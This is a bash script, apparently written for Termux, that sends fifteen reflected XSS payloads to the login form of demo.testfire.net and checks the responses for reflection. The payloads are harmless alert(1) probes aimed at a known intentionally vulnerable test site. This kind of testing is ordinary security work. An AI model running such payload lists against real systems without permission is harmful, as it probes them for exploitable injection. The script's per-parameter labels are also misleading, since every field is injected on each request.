#!/data/data/com.termux/files/usr/bin/bash
# Non-destructive reflected XSS retest on /login.jsp form params
BASE="http://demo.testfire.net"
URL="$BASE/login.jsp"

# Payload variants (encoded for safe HTTP transport)
PAYLOADS=(
  '<script>alert(1)</script>'
  '"><script>alert(1)</script>'
  "'><script>alert(1)</script>"
  '<img src=x onerror=alert(1)>'
  '"><img src=x onerror=alert(1)>'
  '<svg/onload=alert(1)>'
  'javascript:alert(1)'
  '<body onload=alert(1)>'
  '<iframe src=javascript:alert(1)>'
  '<details open ontoggle=alert(1)>'
  '";alert(1);//'
  "'-alert(1)-'"
  '${alert(1)}'
  '{{constructor.constructor("alert(1)")()}}'
  '&#60;script&#62;alert(1)&#60;/script&#62;'
)

echo "=== Reflected XSS retest: $URL ==="
echo "Time: $(date)"
echo

for p in "${PAYLOADS[@]}"; do
  # URL-encode payload
  enc=$(printf '%s' "$p" | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read()))' 2>/dev/null)
  [ -z "$enc" ] && enc=$(printf '%s' "$p" | jq -sRr @uri 2>/dev/null)
  [ -z "$enc" ] && enc="$p"

  for param in uid passwd btnSubmit; do
    body="uid=${enc}&passwd=${enc}&btnSubmit=Login"
    resp=$(curl -s -m 10 -A "losmanchos-xss-retest" -X POST "$URL" \
           -H "Content-Type: application/x-www-form-urlencoded" \
           --data "$body" 2>/dev/null)
    code=$(curl -s -o /dev/null -m 10 -w "%{http_code}" -X POST "$URL" \
           -H "Content-Type: application/x-www-form-urlencoded" \
           --data "$body" 2>/dev/null)
    # Check raw and decoded reflection
    if printf '%s' "$resp" | grep -qF -- "$p" 2>/dev/null; then
      echo "[REFLECT-RAW] param=$param payload=$p http=$code"
    fi
    if printf '%s' "$resp" | grep -qiE 'alert\(1\)|onerror=|onload=|ontoggle=' 2>/dev/null; then
      echo "[REFLECT-PARTIAL] param=$param payload=$p http=$code"
    fi
    echo "--- param=$param payload=$p http=$code len=${#resp}"
  done
  echo
done

echo "=== Done (non-destructive, GET-safe POST only) ==="
